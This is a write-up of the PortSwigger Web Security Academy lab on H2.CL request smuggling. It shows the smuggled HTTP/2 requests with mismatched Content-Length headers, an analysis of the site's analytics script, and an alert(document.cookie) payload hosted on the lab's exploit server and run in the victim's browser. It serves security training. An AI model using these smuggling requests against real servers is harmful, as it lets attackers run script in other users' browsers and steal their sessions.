---
title: "H2.CL Request Smuggling | PortSwigger"
description: >-
  H2.CL Request Smuggling notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# H2.CL Request Smuggling

### H2.CL Request Smuggling

{% embed URL="https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-cl-request-smuggling" %}

This lab is vulnerable to **request smuggling** because the front-end server downgrades **HTTP/2** requests even when they have an ambiguous length.

The objective is to conduct an attack allowing the victim's browser to load and execute a **malware JavaScript file** hosted on the exploit server, containing:

```javascript
alert(document.cookie)
```

The victim user visits the homepage every **10 seconds**.

#### **Switching a 404 via Smuggling**

A length incoherence is required to cause a **404 Not Found**:

```http
POST / HTTP/2
Host: 0a8c00880499cdd181ae9d4900ed000f.web-security-academy.net
Content-Length: 14

test=testing
GET /error/ HTTP/1.1
Host: 0a8c00880499cdd181ae9d4900ed000f.web-security-academy.net
Content-Length: 11

test=test
```

#### **Analysis of Application Behaviour**

The page automatically loads a script:

`resources/js/analytics.js?uid=3309545055`

<figure><img src="../../.gitbook/assets/{F62B3C60-F05D-4E6D-87F7-F140517019A5}.png" alt=""><figcaption></figcaption></figure>

This script generates a random identifier and sends a query to:

```javascript
/analytics?id=<random value>
```

<figure><img src="../../.gitbook/assets/{D9860077-F17F-43EA-A3C6-9F38AC3C193D}.png" alt=""><figcaption></figcaption></figure>

Extract from function:

```javascript
function randomString(length, chars) {
    var result = '';
    for (var i = length; i > 0; --i) result += chars[Math.floor(Math.random() * chars.length)];
    return result;
}
var id = randomString(16, '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ');
fetch('/analytics?id=' + id)
```

#### **Observation of Accepted Paths**

A smuggled query to:

```http
GET /resources HTTP/1.1
Host: test.com
Content-Length: 11

test=test
```

<figure><img src="../../.gitbook/assets/{E415EF65-91A1-46D2-8CA6-45BAD213BACA}.png" alt=""><figcaption></figcaption></figure>

is accepted.

On the other hand, other paths are not.

<figure><img src="../../.gitbook/assets/{BE9B35B3-50E4-40C7-B98B-9AB38093AD5E}.png" alt=""><figcaption></figcaption></figure>

#### **Malicious Script Injection**

We place our payload in the file provided by the exploit server:

* file name: **resources**
* body content:

```javascript
<script>alert(document.cookie)</script>
```

<figure><img src="../../.gitbook/assets/{D8286DCB-E2EE-4DD9-B016-FA707D66A69D}.png" alt=""><figcaption></figcaption></figure>

The victim is redirected to this file, and the browser executes the alert, confirming the exploitation.

<figure><img src="../../.gitbook/assets/{BF87F632-9D21-4148-8EF4-51A8CF572AE1}.png" alt=""><figcaption></figcaption></figure>
